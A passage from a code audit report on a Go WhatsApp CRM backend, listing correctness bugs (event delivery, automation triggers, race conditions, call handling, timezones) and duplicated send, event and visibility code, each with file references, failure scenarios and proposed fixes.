- If the final `UPDATE published_at` fails, or the commit fails, the whole batch of up to 500 is replayed: webhooks are re-sent, stream entries are duplicated, and timeline rows are duplicated (that last one is Suspected, unless the recorder de-duplicates).

**Fix.**
- Track delivery per sink, in a `crm_event_deliveries(event_id, sink, status, attempts, next_attempt_at)` table, and mark an event done only when all sinks succeed.
- Retry with backoff and park poison events after N attempts.
- Make every sink idempotent on `event_id`: an `XAdd` ID derived from the event, a unique activity row per event, and an `Idempotency-Key` header on webhooks.
- Use the claiming transaction for the activity sink.

---

## COR-06: Some trigger filters can never match, because the event payload lacks the key
**Severity:** High · **Status:** Confirmed
**Where:**

| Matcher reads | Location | Event | Payload actually has |
|---|---|---|---|
| `type_key` | `internal/automation/match.go:66` | task events | no `type_key` (`internal/tasks/service.go:382-388`, `internal/handlers/jobs.go:313-318`) |
| `account` | `match.go:50` | `conversation.created` | only `status` (`internal/conversation/service.go:262`) |
| `team_id` | `match.go:63` | `conversation.assigned` | only `assignee_id` (`conversation/service.go:458-461`) |

The builder offers these filters at `frontend/src/components/automations/flow/triggers.ts:68,77,108-112`.

**Failure scenario.** Any rule with a task-type, inbox-account or team filter silently never fires, and the user has no way to know why.

**Fix.** Add the missing keys to the payloads. Add a test asserting that every config key in the trigger catalog exists in the payload of the event that publishes it (see DUP-18).

---

## COR-07: Time-based triggers stall, and they use up the hourly cap on subjects already handled
**Severity:** High · **Status:** Confirmed
**Where:** `internal/automation/timetriggers.go:78-85, 109-115, 164-170` (the queries); `internal/automation/engine.go:191, 242-253` (`rateLimited` INCR before the claim); `engine.go:321-327` (the skip row takes the unique slot).

**Problem.**
- The queries use `Limit(1000)` with no `ORDER BY` and no exclusion of subjects that already ran.
- A "no reply" conversation keeps matching every minute until the customer replies.
- Each re-evaluation goes through `skipReason` → `rateLimited`, which runs `INCR` *before* the claim.
- The skip row is written with the unique `(rule_id, event_id)`, and the event ID is deterministic.

**Failure scenario.**
- Subjects beyond the first 1,000 may never be reached.
- With `max_runs_per_hour` set, the cap is used up within the first minute by subjects that were already processed.
- Genuinely new subjects are skipped as `rate_limited`, and because the skip row takes their unique slot, they never fire, even after the hour resets.

**Fix.**
- Exclude subjects that already have a run row for this rule, and use a stable `ORDER BY` with keyset pagination.
- Check the claim *before* incrementing the rate counter, and only count real runs.
- Don't write a permanent row for a `rate_limited` skip, so the subject can fire later.

---

## COR-08: Run policies (once per contact, cooldown) are check-then-act
**Severity:** High · **Status:** Confirmed in code; needs concurrent load to show.
**Where:** `internal/automation/engine.go:207-230` (`policyReason` reads `automation_contact_state`), `engine.go:343,360` (state written only in `finish`).

**Problem.** The policy state is written only after every action has run. The unique claim covers only `(rule, event)`, not `(rule, contact)`.

**Failure scenario.** Two events for the same contact are handled at the same time, for example by two consumer replicas, a reclaim alongside a normal read, or the time-trigger job alongside the stream consumer. Both pass the check, and a "once per contact" welcome template goes out twice.

**Fix.** Claim the policy slot atomically at the start of the run, for example `INSERT ... ON CONFLICT (rule_id, contact_id) DO UPDATE ... WHERE last_run_at < now() - cooldown RETURNING`, and don't run unless a row is returned.

---

## COR-09: Rule failures are swallowed, and a crash after the claim loses the run
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/automation/engine.go:71-79` (`Handle` logs and continues), `internal/automation/consumer.go:144-153` (`MaxDeliveries`).

**Problem.**
- Any `runRule` error is logged and the loop continues, including DB errors in the claim or in condition evaluation. The consumer then acks the message, so `MaxDeliveries` only ever applies to `Enabled()` failures.
- A crash between `claim` and `finish` leaves a run row with an empty status. Redelivery hits the claim conflict, so the actions never run.

**Failure scenario.** A transient DB error silently skips a rule for that event, so no follow-up task is created and nobody knows.

**Fix.**
- Return transient errors so the message isn't acked and gets redelivered.
- Treat a claim that exists with an empty or `running` status older than X minutes as reclaimable.
- Show "failed" and "abandoned" runs in run history.

---

## COR-10: A failed wait resume strands the run
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/automation/flow.go:264-277` (`ResumeWaits`).

**Problem / Scenario.** The wait is flipped to `resumed` *before* `resume` is called. Any error inside `resume` (a DB blip, a `park` failure) or a crash leaves the run "waiting" forever, with no retry.

**Fix.** Flip the status in the same transaction as the resumed step's state change, or use a `resuming` status with a lease that expires, and retry on failure.

---

## COR-11: "Contact created" is published twice, and `Resolve` isn't transactional
**Severity:** Medium · **Status:** ✔ Verified
**Where:**
- Correct publish: `internal/contacts/lifecycle.go:307` (`PublishTx`)
- Duplicate publish, inbound: `internal/handlers/chatbot_processor.go:186-193`
- Duplicate publish, address-book sync: `internal/handlers/webhook.go:812-819`
- `Resolve` runs create, `seedSystemFields` and publish as separate statements: `lifecycle.go:153-307`
- Run idempotency: `internal/database/postgres.go:407`

**Problem.** The handler sites publish `contact.created` again after the lifecycle service has already published it. And because `Resolve` isn't wrapped in a transaction, its `PublishTx` gives no atomicity.

**Failure scenario.**
- Two outbox rows, so two timeline activities and two webhook deliveries per new contact.
- Automation runs are idempotent only on `(rule_id, event_id)`, and the two events have different IDs, so rules on `contact.created` can run twice (Suspected; it depends on the run policy).
- A crash mid-`Resolve` leaves a contact with no system fields, or no event.

**Fix.** Delete the two handler publishes. Wrap `Resolve` in a transaction.

---

## COR-12: Some report date ranges are off by a day, and end-of-day is wrong on DST days
**Severity:** Medium · **Status:** Confirmed
**Where:**
- `parseDateRange` uses the org timezone: `internal/handlers/helpers.go:128`
- `parseDateParam` uses UTC: `helpers.go:78`. It's used by `call_logs.go:69-75` and `campaigns.go:94-98`, so the S11 timezone rule isn't applied there.
- `optionalDateArg` uses UTC (`internal/handlers/deals.go:494`), and its result is then re-read in the org zone by `reports.NewRange` (`internal/reports/reports.go:57-84`).
- `helpers.endOfDay` adds 24h − 1ns; `reports.endOfDay` is calendar-based.

**Failure scenario.**
- For an org in New York, a CRM report for "Dec 1" is computed for Nov 30, because `2026-12-01T00:00Z` read in New York is Nov 30.
- Call-log and campaign date filters ignore the org's timezone.
- On DST change days, "end of day" is an hour off.

**Fix.** One `DateRange(r, loc)` helper that parses in the org location and computes calendar day boundaries. Delete the other two parsers.

---

## COR-13: A failed call-transfer claim isn't rolled back, and the agent's connection can leak
**Severity:** High · **Status:** Confirmed
**Where:** `internal/calling/transfer.go:466-475` (claim), error paths at `:486-541`, peer-connection assignment at `:545-549`.

**Problem.**
- `ConnectAgentToTransfer` sets the status to Connected, closes `TransferAccepted` (which stops rotation and timeout), and broadcasts "connected".
- None of the later error paths (SDP, answer, the 15-second ICE wait) restore Waiting.
- If the caller hangs up during the ICE wait, cleanup runs first, and then `session.AgentPC = agentPC` stores a live peer connection on a dead session.

**Failure scenario.**
- The caller is left on hold music indefinitely, with no agent and no re-offer.
- The leaked peer connection is never closed, so UDP sockets and pion goroutines pile up.

**Fix.**
- On any error after the claim, restore Waiting, re-arm rotation and timeout, and broadcast.
- Before storing `AgentPC`, re-check under the session lock that the session is still alive. If it isn't, close the peer connection.

---

## COR-14: A DTMF send can hit a closed channel and crash the process
**Severity:** Medium · **Status:** Suspected
**Where:** `internal/calling/dtmf.go:41` (`sendDTMFDigit` reads `session.DTMFBuffer` without the lock), `internal/calling/session.go:394-395, 465-467` (`cleanupSession` nils the field and then closes the channel).

**Failure scenario.** A DTMF packet is processed while the call hangs up. The result is "send on closed channel", a panic in a goroutine with no recover, which takes down the whole server.

**Fix.** Read the channel under the session lock, and never close a channel that other goroutines send on. Signal shutdown with a separate `done` channel and a `select`.

---

## COR-15: `MaxCallDuration` is never enforced
**Severity:** Low/Medium · **Status:** Confirmed
**Where:** `internal/calling/session.go:177` (defaulted only; no timer anywhere).

**Failure scenario.** A lost "call ended" webhook, combined with a peer connection that never reports Failed, keeps a session and its peer connections alive indefinitely.

**Fix.** Start a timer when the call starts that tears the session down at `MaxCallDuration`. Also add a sweep for sessions with no media activity.

---

## COR-16: The automation dry run gives a different answer than a real run
**Severity:** Low/Medium · **Status:** Confirmed
**Where:** `internal/automation/flow.go:108-121` (condition steps query the real DB), `internal/automation/engine.go:312-318` (the tester writes a run row).

**Problem.** Dry-run actions correctly write nothing, but later condition steps read the real database, so they don't see what earlier steps "would have" done. The tester also writes a run row. That is by design, but it contradicts "writes nothing".

**Failure scenario.** "Add tag VIP → if tagged VIP → …" takes the else branch in the tester and the then branch live.

**Fix.** Keep a simulated overlay in the dry-run context (tags, fields and stage the run would have set) and evaluate conditions against the DB state merged with that overlay. Mark tester run rows as `dry_run=true`, and say so in the UI copy.

---

## COR-17: A scheduled campaign is stranded when no queue is available
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/jobs.go:452-470`.

**Problem / Scenario.** The job sets the status to `processing` and *then* returns an error when the queue is unavailable. The comment says it "keeps it scheduled", but nothing will ever pick it up again. The campaign sits in "processing" forever.

**Fix.** Check queue availability before changing the status, or roll the status back on error, inside a transaction.

---

## COR-18: Send-by-phone creates contacts outside the lifecycle service (plan item X4, still unfixed)
**Severity:** Medium · **Status:** Confirmed
**Also found as:** DUP-01 (template API row) and DUP-03 (contact resolution).
**Where:** `internal/handlers/messages.go:850-868` (`SendTemplateMessage` without `contact_id`).

**Problem.**
- It looks up `phone_number = ?` with no normalisation, then `DB.Create`s the contact directly, bypassing `contacts.Service`.
- The `contact_id` branch skips the agent contact scope.

**Failure scenario.**
- A deleted contact's number creates a new live contact.
- "+1555…" and "1555…" become duplicates.
- The new contact gets no source, no lifecycle stage and no `contact.created` event, so automations on new contacts never see it.

**Fix.** Use `Contacts().Resolve` with the org's default country code. Apply the visibility scope on the `contact_id` branch.

---

## COR-19: One slow webhook endpoint makes other webhooks lose events
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/crm_events.go:85-108`.

**Problem.** All of an event's webhooks share one 2-minute budget. One slow endpoint (3 × 30s plus backoff) uses most of it. The remaining webhooks are skipped with no delivery record, after the event has already left the outbox.

**Failure scenario.** An org's Zapier hook times out, and its Slack hook silently never receives the event.

**Fix.** Give each webhook its own delivery job, with its own retries and a delivery record. See the per-sink delivery table in COR-05.

---

## COR-20: SLA "auto-close" leaves the chatbot session active
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/sla_processor.go:535-657`.

**Problem / Scenario.** Client-inactivity auto-close clears contact columns but leaves `chatbot_sessions` active. When the customer writes again days later, the bot resumes a stale prompt ("Please enter your date of birth") instead of starting over.

**Fix.** End the session through a single `Sessions.End()` (see DUP-11).

---

## COR-21: `TimeoutStaleChatSessions` applies the shortest account timeout to every account
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/chatbot_processor.go:1751`.

**Problem / Scenario.** The job loops over every per-account settings row, but filters sessions by org only. An org with one account set to a 5-minute timeout and another set to 24 hours times out *all* sessions after 5 minutes.

**Fix.** Filter sessions by account as well, using each account's own timeout.

---

## COR-22: SLA per-account settings are ignored for every account but one
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/sla_processor.go:77-84`.

**Problem / Scenario.** The SLA pass keeps only the first settings row per org. Other accounts' SLA thresholds and escalation settings never apply.

**Fix.** Evaluate SLA per account, using that account's settings.

---

## COR-23: The campaign worker sends differently from every other path
**Severity:** Medium · **Status:** Confirmed
**Also found as:** DUP-01 (send paths).
**Where:** `internal/worker/worker.go`. No `ButtonURLParamsToComponents` at `:350-358`; no BSUID at `:357`; emits `message.outgoing` at `:413`; logs and still sends when saving the message row fails at `:197`.

**Problem / Scenario.**
- A template with a dynamic URL button works from the API and fails from a campaign.
- The recipient has no BSUID.
- It emits `message.outgoing` (the echo event) instead of `message.sent`, so automations and webhooks listening for `message.sent` never see campaign sends.
- If saving the message row fails, it logs and sends anyway, so the message exists in WhatsApp but not in the CRM.

**Fix.** Move the worker onto the shared messaging service (DUP-01).

---

## COR-24: Template-API sends are recorded wrongly and checked differently
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/messages.go:725` onwards:
- Its own case-sensitive approval check at `:833` runs before `CheckTemplate` at `:988`.
- Its own missing-params loop at `:888-899` runs before the OTP auto-fill.
- It always uses `DefaultSendOptions`; `APISendOptions` at `:135` is unused.

**Problem / Scenario.**
- API-key sends are stored as `sender_type=agent`, so reports and automations can't tell API sends from human sends.
- A template status of "approved" in a different case is rejected.
- An OTP template fails the parameter check before auto-fill gets a chance to run.

**Fix.** Use `APISendOptions` for API-key callers. Remove the duplicate approval and params checks and rely on `CheckTemplate` in the messaging service.

---

## COR-25: Agent chat doesn't enforce the 24-hour reply window
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/contacts.go:675, 877`. The comment in `internal/messaging/rules.go` itself calls this out.

**Problem / Scenario.** There is no `CheckFreeText`. An agent types a free-form reply to a customer who last wrote three days ago. The UI accepts it, Meta rejects it, and the agent sees a generic failure instead of "use a template".

**Fix.** Call `CheckFreeText` (via the messaging service), and show a clear "outside the 24-hour window, send a template" message.

---

## COR-26: Bot and SLA messages skip the window check and the `message.sent` webhook
**Severity:** Medium · **Status:** Confirmed
**Where:** chatbot, keyword and flow sends at `internal/handlers/chatbot_processor.go:538-680` (`DispatchWebhook=false`); SLA and inactivity sends at `internal/handlers/sla_processor.go:400, 591, 629`.

**Problem / Scenario.**
- Bot messages never trigger the org's `message.sent` webhook, so integrations miss them.
- SLA and inactivity messages have no window check and no webhook.

**Fix.** Use one send path with consistent policy and events (DUP-01).

---

## COR-27: The same CRM action renders differently in a chatbot than in an automation
**Severity:** Medium · **Status:** Confirmed
**Also found as:** DUP-06 (variable context).
**Where:** `chatRunContext` at `internal/handlers/chatbot_crm_nodes.go:202-222` hand-builds `contact{id, profile_name, phone_number}` and ignores the `ctx.crm` that was already built.

**Problem / Scenario.** A "create task" action with title `Call {{contact.name}} about {{contact.fields.plan}}` renders correctly from an automation, but with blanks from a chatbot CRM node or a keyword action.

**Fix.** Use `ctx.crm` (from `crmcontext.Build`) in `chatRunContext`.

---

## COR-28: Keyword, greeting, fallback and out-of-hours messages are never rendered
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/chatbot_processor.go:286, 380`; `matchKeywordRules` at `:453-537`.

**Problem / Scenario.** An admin writes the greeting "Hi {{contact.name}}!", and the customer receives the literal text `Hi {{contact.name}}!`.

**Fix.** Render these bodies through `RenderOwned` with the CRM context.

---

## COR-29: Some changes emit no event, so automations and webhooks never see them
**Severity:** Medium · **Status:** Confirmed
**Also found as:** DUP-04.
**Where:**
- `AssignContact` changes the owner at `internal/handlers/contacts.go:1271` with no `contact.assigned` event and no audit entry. Bulk (`contacts_bulk.go:238`) and `crmactions` (`contact_actions.go:323`) do emit it.
- Field writes with no `field_changed` or `lifecycle_stage_changed`:
  - chatbot `save_to_field` (`chatbot_graph_runner.go:437`)
  - `field_mapping` (`chatbot_crm_nodes.go:379`)
  - panel sync (`chatbot_crm_nodes.go:438`)
  - import (`contacts_import.go:337`)
- Transfers created by the chatbot, keyword rules or automations go through `saveAndFinalizeTransfer` (`agent_transfers.go:1163-1204`) with no `transfer.created`. Only the HTTP create emits it (`:555`).

**Failure scenario.** A "lifecycle stage changed" automation fires when a flow uses a `set_field` CRM node, but not when the same flow uses `save_to_field`. A "transfer created" webhook misses every bot-initiated transfer.

**Fix.** Emit events from the services (`customfields.SetValues`, `transfers.Service.Create`, contact owner change), not the handlers (DUP-04).

---

## COR-30: Single-contact tag edits are case-sensitive, and all tag and field edits can lose updates
**Severity:** Low/Medium · **Status:** Confirmed (lost updates: Suspected)
**Also found as:** DUP-05.
**Where:** `tagDifference` at `internal/handlers/contacts.go:1468` (case-sensitive); single-contact path `contacts.go:1395-1440`; bulk `contacts_bulk.go:160-240`; `crmactions` `contact_actions.go:40-80, 161`.

**Problem / Scenario.**
- "VIP" and "vip" are treated as different tags in the single-contact editor, but as the same tag in bulk and in automations.
- All three paths read-modify-write the tag array with no lock. An agent and an automation tagging at the same moment lose one of the changes.

**Fix.** One mutation path (DUP-05), using an atomic SQL array update or a row lock.

---

## COR-31: A conversation assignee can receive messages but can't open the contact
**Severity:** Low/Medium · **Status:** Suspected
**Also found as:** DUP-08 (visibility).
**Where:** the WebSocket audience (`internal/handlers/message_audience.go:23-80`) also grants `conversations.assignee_id` and looks only at the latest open conversation. The SQL scopes (`contacts.go:223-263`, `contactquery/compile.go:73-105`) do neither.

**Failure scenario.** An agent who is assigned the conversation, but doesn't own the contact and has no active transfer, sees messages arrive live and then gets a 404 when opening the contact.

**Fix.** One visibility definition (DUP-08).

---

## COR-32: Contact phone handling is inconsistent, which creates duplicates
**Severity:** Medium · **Status:** Confirmed (duplicate creation: Suspected)
**Also found as:** DUP-03.
**Where:**
- `DefaultCountryCode` is passed only by manual create (`contacts.go:1554`) and import. The worker (`worker.go:99`), inbound, call and echo paths omit it.
- Campaign `AddRecipients` stores raw phone numbers with no `contact_id`: `internal/handlers/campaigns.go:695-704`.

**Failure scenario.** A campaign CSV containing `0321…` creates a second contact instead of matching the imported `92321…`.

**Fix.** Resolve every phone through `lifecycle.Resolve` with the org's country code, and link `contact_id` on campaign recipients.

---

## COR-33: Message rows and conversation links are written in separate transactions
**Severity:** Low/Medium · **Status:** Confirmed
**Also found as:** DUP-02.
**Where:** all four message-recording paths (`messages.go:158-276, 450-526`; `worker.go:385-430`; `chatbot_processor.go:1596-1700`; the echo handler in `webhook.go` at about `:690-770`).

**Problem / Scenario.** Each path inserts the message, *then* links the conversation and updates the contact, without a shared transaction. A failure in between leaves a message attached to no conversation, or a contact whose "last message" preview is stale.

**Fix.** A single recorder that writes everything in one transaction (DUP-02).

---

## COR-34: Reactions bypass the WhatsApp client
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/contacts.go:1166, 1178-1222`.

**Problem / Scenario.** Reactions are sent with a hand-built HTTP POST to Meta inside a goroutine, bypassing `pkg/whatsapp`. There is no BSUID, no error reported back to the user, and no retry. The broadcast goes to the whole org (SEC-28).

**Fix.** Send reactions through `pkg/whatsapp` via the messaging service.

---

## COR-35: The `message.sent` actor ignores the sender type
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/messages.go:619-633`.

**Problem / Scenario.** The actor is always `SystemActor` unless there is a user, and Origin and depth aren't passed along. An automation's send therefore looks like a system send, and loop protection can't follow chains that go through messages (related to COR-01).

**Fix.** Derive the actor from `sender_type`, and carry the Origin.

---

## COR-36: Consumer reclaim logic differs between the two Redis stream consumers
**Severity:** Low · **Status:** Confirmed
**Also found as:** DUP-13.
**Where:** `internal/queue/redis.go:131-245` (XClaim, at startup only), `internal/automation/consumer.go:68-175` (XAutoClaim).

**Problem / Scenario.** Campaign jobs that a running worker failed to ack are only reclaimed after a restart (see COR-03 item 4). Automation events are reclaimed continuously. Two implementations of the same pattern behave differently.

**Fix.** One consumer-group helper with periodic `XAUTOCLAIM`.

---

## COR-37: `messaging.MissingParams` never runs
**Severity:** Low · **Status:** Confirmed
**Where:** all four `CheckTemplate` callers pass `nil` params.

**Problem / Scenario.** The shared missing-parameter check never runs, so each caller keeps its own loop (`messages.go:888-899`, `automation_actions.go:91-95`, and the worker). They disagree on OTP and URL-button parameters.

**Fix.** Pass the real params to `CheckTemplate` and delete the per-caller loops, or delete `MissingParams`.

---

## COR-38: The outbox relay runs on every replica, and the scheduler on one
**Severity:** Low · **Status:** Confirmed (information)
**Where:** the relay polls every second on every replica (`internal/crmevents/relay.go:111`, `FOR UPDATE SKIP LOCKED`). The leader-locked `scheduler` runs 12 jobs (`internal/handlers/jobs.go:22`).

**Problem.** This is correct thanks to `SKIP LOCKED`, but with debug logging on, every replica writes the outbox query to the log once a second, which you can see in the dev log. On many replicas this becomes a noticeable steady load on the DB.

**Fix.** Use `LISTEN/NOTIFY` to wake the relay, with a slower fallback poll. Don't log the poll query at debug level.

---

# Part 3: Backend duplication and integration

## How the features connect today

- **Inbound.**
  - `webhook.go` calls `processIncomingMessageFull` (`chatbot_processor.go:141`).
  - The contact is resolved via `Contacts().Resolve`.
  - The message is saved by `saveIncomingMessage` (`:1596`), which calls `conversation.TouchInbound`, broadcasts directly over the WebSocket, and calls `PublishEvent` after commit.
  - The chatbot then runs keyword rules, then flows (graph runner), then AI. All three send through `SendOutgoingMessage`.
- **Outbound.**
  - `handlers.SendOutgoingMessage` (`messages.go:158`) is used by agent chat, the template API, the chatbot, SLA and automation.
  - The campaign worker has its own path (`worker.go:70-430`).
  - Reactions and call-permission requests talk to Meta directly.
  - `internal/messaging` holds only pure rule functions; it is not a service.
- **Events.**
  - `internal/{contacts, conversation, deals, tasks, dedupe, crmactions}` publish to the outbox inside their transaction (`PublishTx`).
  - Handlers call `PublishEvent` after commit at about 26 sites.
  - The relay fans out to activity, the Redis stream (automation consumer), the WebSocket and webhooks.
  - Separately, about 18 handler sites call `BroadcastToOrg` directly.
- **Actions.**
  - `crmactions` is genuinely shared by automation (`automation/flow.go:84,93`), chatbot CRM nodes and keyword rules (`chatbot_crm_nodes.go:51,281`).
  - The *variable context* each caller hands it is not shared (DUP-06).
- **Jobs.**
  - One leader-locked `scheduler` runs 12 jobs (`jobs.go:22`).
  - The outbox relay runs on every replica.
  - There are two Redis-stream consumers: the campaign `queue` and the automation consumer.

The shared packages are well designed: the `crmevents` outbox and relay, `contacts.Service`, `crmactions`, `crmcontext`, `schedule`, `scheduler`, `contactquery`, `entityrefs` and `transfers`. The problem is that `internal/handlers` still holds its own copies of messaging, event emission, rendering, visibility and session handling, and those copies have drifted.

---

## DUP-01: Eight paths send a WhatsApp message, each with different rules
**Severity:** High · **Status:** Confirmed
**Related bugs:** COR-02, COR-18, COR-23, COR-24, COR-25, COR-26, COR-34, COR-35, SEC-05, SEC-14.

| Path | Location | Reply window | Template approval | Opt-out | Params check | Event | Webhook | Other differences |
|---|---|---|---|---|---|---|---|---|
| Agent chat | `contacts.go:675, 877` | **not checked** | — | — | — | `message.sent` | yes | — |
| Template API | `messages.go:725` | via CheckTemplate | own case-sensitive check (`:833`) + CheckTemplate (`:988`) | yes | own loop (`:888-899`) before OTP auto-fill | `message.sent` | yes | creates contacts raw (`:851-867`); unsafe `http.Get` (`:934`); always `sender_type=agent` |
| Chatbot / keyword / flow | `chatbot_processor.go:538-680` | yes | yes | yes | — | `message.sent` | **no** (`DispatchWebhook=false`) | — |
| SLA / inactivity | `sla_processor.go:400, 591, 629` | **no** | — | — | — | yes | **no** | — |
| Automation | `automation_actions.go:34-112` | yes (wrong column, COR-02) | yes | yes | third loop (`:91-95`) | yes | yes | — |
| Campaign worker | `worker.go` | n/a (templates) | yes | yes | own | **`message.outgoing`** (`:413`) | — | no URL-button params (`:350-358`); no BSUID (`:357`); sends even if row save fails (`:197`) |
| Reaction | `contacts.go:1166, 1178-1222` | — | — | — | — | — | — | hand-built HTTP POST in a goroutine; no BSUID; org-wide broadcast |
| Call-permission request | `outgoing_calls.go:149` | — | — | — | — | — | — | direct client call; **no message row**; unscoped contact lookup (`:133`) |

**Consolidation.** Make `internal/messaging` a real `messaging.Service` that needs only the DB and the WhatsApp client, so the campaign worker can use it too:

1. **Policy.** Reply window based on `last_inbound_at`, template approval, marketing opt-out, and parameters (one `CheckTemplate` with real params).
2. **Persist**, in one transaction: message row, conversation link, contact last-message update, and `PublishTx(message.sent{sender_type, origin})`.
3. **Transport** through `pkg/whatsapp`, then record the Meta message ID.
4. Real-time updates go out through the relay, not direct broadcasts.

Move all eight paths onto it, reactions and call permissions included. Use `APISendOptions` for API keys. **Effort: L.**

---

## DUP-02: "Record a message" is implemented four times
**Severity:** Medium · **Status:** Confirmed
**Related bugs:** COR-23, COR-33.
**Where:**
1. `SendOutgoingMessage` + `finalizeMessageSend`: `internal/handlers/messages.go:158-276, 450-526`
2. `worker.recordCampaignSend`: `internal/worker/worker.go:385-430`
3. `saveIncomingMessage`: `internal/handlers/chatbot_processor.go:1596-1700`
4. The echo handler in `internal/handlers/webhook.go` (about `:690-770`)

**What differs.** Each inserts the row, links the conversation (not in the same transaction), updates the contact's last message, broadcasts and emits an event. They differ in:
- event name (`message.sent` vs `message.outgoing`)
- preview format (`[Template: X]` vs `Template: X`)
- broadcast channel

**Consolidation.** A `messaging.Recorder` that needs only the DB and does all of the above in one transaction, plus `PublishTx`. Real-time updates go out through the relay. Part of DUP-01.

---

## DUP-03: Contact resolution and phone handling are still split
**Severity:** Medium · **Status:** Confirmed
**Related bugs:** COR-18, COR-32.
**Where:**
- `messages.go:851-867` creates contacts raw.
- `contactutil.GetOrCreateContact` (`internal/contactutil/contactutil.go:17-70`) has **no callers**, yet it still auto-restores deleted contacts.
- `contactutil.FindContact`, used by address-book sync remove (`webhook.go:823`), only tries `+` / no-`+`. It doesn't use `phoneutil.Variants`, `phone_normalized` or BSUID.
- `DefaultCountryCode` is passed only by manual create (`contacts.go:1554`) and import. Worker (`worker.go:99`), inbound, call and echo paths omit it.
- Campaign `AddRecipients` stores raw phones with no `contact_id` (`campaigns.go:695-704`).
- The `+`-strip transform in `importConfigs` (`import_export.go:133-143`) is dead: contacts go to `importContacts` at `:527` instead.

**Consolidation.**
- Use `lifecycle.Resolve(orgID, phone, opts{CountryCode: org.DefaultCountryCode})` everywhere.
- Make `FindContact` use the same normalisation, or replace it with a `Lookup` method on the contacts service.
- Delete `contactutil` and the dead import transform.

---

## DUP-04: Event emission happens in three styles
**Severity:** Medium · **Status:** Confirmed
**Related bugs:** COR-11, COR-29, SEC-28, SEC-34.
**Where:**
- **Inside the transaction (correct):** `internal/{contacts, conversation, deals, tasks, dedupe, crmactions}` via `PublishTx`.
- **After commit (`PublishEvent`), about 26 sites in handlers:** `agent_transfers.go`, `contacts.go`, `contacts_bulk.go`, `jobs.go`, `sla_processor.go`, `webhook.go`, `conversation_notes.go`, `custom_actions.go`, `chatbot_*.go`, and `calling/events.go`.
- **Direct `BroadcastToOrg`:** about 18 handler sites, alongside the relay's ID-only typed events (`crm_events.go:395`).
- **Not emitted at all:** see COR-29.
- **Dead code:** the legacy `DispatchWebhook` / `dispatchWebhookAsync` (`internal/handlers/webhook_dispatch.go:66-120`) have zero callers.

**Risk.** Events emitted after commit are lost on a crash between the commit and the publish. Direct broadcasts skip visibility filtering. Missing events make automations unreliable.

**Consolidation.**
- Rule: *only services publish, always with `PublishTx`, and real-time updates come only from the relay.*
- Move the remaining handler emits into the services they belong to.
- Delete `DispatchWebhook`.
- Write audit entries in the same transaction.

---

## DUP-05: Tag, owner and field changes are implemented three times
**Severity:** Medium · **Status:** Confirmed
**Related bugs:** COR-29, COR-30.

| Path | Location | Case | Creates missing tags (`ensureTags`) | Events | Origin |
|---|---|---|---|---|---|
| Single contact | `contacts.go:1395-1440` | sensitive (`:1468`) | no | after commit | no |
| Bulk | `contacts_bulk.go:160-240` | insensitive | — | after commit | no |
| `crmactions` | `contact_actions.go:40-80, 161` | insensitive | yes | in transaction | yes |

Building the `field_changed` event is also duplicated: `contacts.go:1906-1925` vs `contact_actions.go:218-245`. All three paths are read-modify-write with no lock.

**Consolidation.** Handlers call the `crmactions` executors with a user actor, or both move into a `contacts.Mutator`. `customfields.SetValues` emits field and lifecycle events in the transaction.

---

## DUP-06: Variable context and placeholder rendering aren't unified
**Severity:** Medium · **Status:** Confirmed
**Related bugs:** COR-27, COR-28.

**Context builders:**
- `crmcontext.Build` is used by automation (`engine.go:292`), canned responses (`:482`), the chat graph (`:139`) and custom actions (`:330`).
- Parallel builders:
  - `chatRunContext` (`chatbot_crm_nodes.go:202-222`)
  - `campaign_params.go` `resolveParam`, which maps `contact.*` by hand
  - `ai_contact_context.go`
  - legacy session seeding (`chatbot_graph_runner.go:127-131`) plus `WithLegacyAliases`: two alias mechanisms

**Inside the chatbot.** Message, buttons and prompt nodes use `ctx.vars()`, which includes CRM data. These use `SessionData` only:
- api_call (`:505, 542`)
- set_variable (`:708`)
- AI (`:747`)
- transfer notes (`:798`)
- webhook (`:841`)
- WhatsApp Flow (`:960-962`)
- end (`:1001`)
- completion (`:1131`)

**Missing-variable behaviour differs:**
- `templating.Process` blanks it (`crmactions/config.go:121`, chatbot `processTemplate`).
- `RenderEscaped` leaves it literal (custom actions, IVR).
- `RenderOwned` leaves non-owned paths literal (canned responses).

**Path walkers.** There are three dotted-path walkers: `templating.NestedValue`, `templating.LookupNested` and `crmcontext.lookup` (`:302`). `template_engine.go` is a pure alias shim.

**Meta parameters.** `templateutil` (Meta `{{1}}` params) is legitimately separate, but it has two body renderers: `ReplaceWithStringParams` (send path) and `ReplaceWithJSONBParams` (worker).

**Consolidation.**
- `crmcontext.Build` is the only context builder. The chatbot merges session data *on top of* it.
- One path walker, and one documented missing-variable policy (with an explicit option for each call site).
- Delete `template_engine.go`.
- Merge the two `templateutil` body renderers.

---

## DUP-07: Six implementations of outbound HTTP calls, with inconsistent escaping
**Severity:** High · **Status:** Confirmed
**Related bugs:** SEC-05, SEC-22, SEC-25.

| Caller | Location | Escaping | SSRF-safe |
|---|---|---|---|
| Custom actions | `custom_actions.go:434-445` | correct | yes |
| IVR | `ivr.go:416-422` | correct | yes |
| `crmactions` `call_webhook` (automation, chatbot CRM node) | `reach_actions.go:56-85` | **raw** | yes |
| Chatbot `executeConfiguredAPI` (api_call, webhook, AI context) | `chatbot_processor.go:772-805` | **raw over customer input** | yes |
| `postFlowCompletion` | chatbot | builds JSON properly | yes |
| Template API header media | `messages.go:934` | n/a | **no** |
| SSO token exchange | `sso.go:207-245` | n/a | **no** |

**Consolidation.** One `safehttp.Request` builder that takes `{method, url template, header templates, body template, escape mode, timeout, max body}`, with `crmactions.render` taking an escape mode. Every caller uses it.

---

## DUP-08: "Who can see this contact" is defined three times
**Severity:** Medium · **Status:** Confirmed
**Related bugs:** SEC-15, SEC-28, COR-31.
**Where:**
1. `scopeAssignedContact` + `queueVisibleContactIDs`: `internal/handlers/contacts.go:223-263`
2. `contactquery.Scope`: `internal/contactquery/compile.go:73-105`
